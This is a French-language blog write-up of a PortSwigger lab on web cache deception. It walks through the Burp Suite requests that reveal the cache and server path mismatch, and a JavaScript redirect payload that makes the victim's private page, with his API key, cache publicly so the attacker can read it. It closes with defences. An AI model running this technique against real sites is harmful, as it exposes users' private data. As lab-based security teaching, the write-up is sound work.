# Web Cache Deception

- **Source URL:** https://medium.com/@kernraphael664/web-cache-deception-comment-jai-vol%C3%A9-la-cl%C3%A9-api-d-un-utilisateur-avec-burp-suite-9bede6cf963f?source=rss------bug_bounty-5
- **Fetched from:** https://medium.com/feed/@kernraphael664
- **Fetched:** 2026-12-11
- **Channel:** @dailybountywriteup
- **Telegram message:**  (id 13801)
- **Method:** medium-rss-content readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
*Étudiant en Cybersécurité | Cameroun 🇨🇲*

*⚠️* ***Avertissement*** *: Toutes les techniques présentées ici ont été pratiquées dans un environnement légal et contrôlé (PortSwigger Labs). N’utilisez jamais ces techniques sur des systèmes sans autorisation explicite.*

### Introduction

Aujourd’hui je vais vous expliquer comment j’ai résolu mon premier lab de **Web Cache Deception** sur PortSwigger Web Security Academy. Cette vulnérabilité permet à un attaquant de voler des données privées d’un utilisateur en trompant le système de cache d’un serveur web.

Si vous débutez en cybersécurité comme moi, cet article est fait pour vous !

### C’est quoi le Web Cache Deception ?

Imaginez un hôtel avec un réceptionniste et un vestiaire :

- Le **réceptionniste** = le serveur web
- Le **vestiaire** = le cache CDN
- La **clé API** = une donnée privée de l’utilisateur

L’attaque consiste à tromper le vestiaire pour qu’il stocke publiquement des documents privés !

URL normale :

/my-account → page privée (non cachée) ✅

URL piégée :

/my-account/abc.js → serveur sert /my-account

→ cache voit .js → met en cache ! 😈

### Environnement utilisé

- **OS** : Kali Linux
- **Proxy** : Burp Suite Community Edition
- **Navigateur** : Chromium
- **Plateforme** : PortSwigger Web Security Academy

### Étape 1 — Identifier la cible

Je me suis connecté avec les credentials wiener:peter et j'ai remarqué que la page /my-account contient une **clé API privée**.

Dans **Burp Suite → Proxy → HTTP History** j’ai capturé la requête :

GET /my-account HTTP/2

Host: LAB-ID.web-security-academy.net

Cookie: session=xxxxx

### Étape 2 — Identifier la discordance

J’ai envoyé la requête dans le **Repeater** et testé plusieurs URLs :

**Test 1 — Ajouter un segment arbitraire**

GET /my-account/abc HTTP/2

→ Réponse identique à /my-account !

→ Le serveur ignore /abc ✅

**Test 2 — Ajouter une extension statique**

GET /my-account/abc.js HTTP/2

→ X-Cache: miss

→ Cache-Control: max-age=30

**Test 3 — Renvoyer dans les 30 secondes**

GET /my-account/abc.js HTTP/2

→ X-Cache: hit ✅ Faille confirmée !

La discordance est confirmée :

- Le **serveur web** ignore /abc.js et sert /my-account
- Le **cache** voit .js et met la réponse en cache publiquement !

### Étape 3 — Créer l’exploit

J’ai créé ce payload pour forcer carlos à visiter l’URL piégée :

html

\<script>

document.location="https://LAB-ID.web-security-academy.net/my-account/wcd.js"

\</script>

Ce script force automatiquement le navigateur de carlos à visiter l’URL piégée sans qu’il s’en rende compte.

**Ce qui se passe :**

1\. Carlos visite ma page piégée

↓

2. Son navigateur est redirigé vers /my-account/wcd.js

↓

3. Le serveur retourne SA page /my-account (avec SA clé API)

↓

4. Le cache stocke SA réponse publiquement !

↓

5. Je visite la même URL → je vois SA clé API 🎉

### Étape 4 — Récupérer la clé API

Après avoir livré l’exploit à carlos via l’exploit server, j’ai visité :

https://LAB-ID.web-security-academy.net/my-account/wcd.js

La réponse cachée contenait la clé API de carlos !

**Lab résolu ✅**

### Comment se protéger ?

ProtectionDescriptionCache-Control: no-storeNe jamais mettre en cache les pages privéesVérifier l'URL complèteNe pas ignorer les segments supplémentairesAuthentification sur le cacheVérifier les cookies avant de servir le cache

### Ce que j’ai appris

- ✅ Comment fonctionne un cache CDN
- ✅ Utilisation de Burp Suite Repeater
- ✅ Différence entre X-Cache: miss et hit
- ✅ Comment construire un exploit JavaScript
- ✅ L’importance de Cache-Control: no-store

### Ressources pour aller plus loin

- 🔗 PortSwigger Web Security Academy : portswigger.net/web-security/web-cache-deception
- 🔗 Documentation Burp Suite : portswigger.net/burp/documentation
- 🔗 OWASP : owasp.org

### Conclusion

Le Web Cache Deception est une vulnérabilité fascinante qui montre l’importance de bien configurer les headers de cache. En tant que débutant en cybersécurité depuis le **Cameroun** 🇨🇲, je suis fier d’avoir résolu ce premier lab et je continuerai à documenter mon parcours ici !

**Prochain article** : Exploitation des délimiteurs encodés dans le Web Cache Deception 🔜

*Si cet article vous a aidé, laissez un 👏 et suivez-moi pour plus de contenus sur la cybersécurité !*
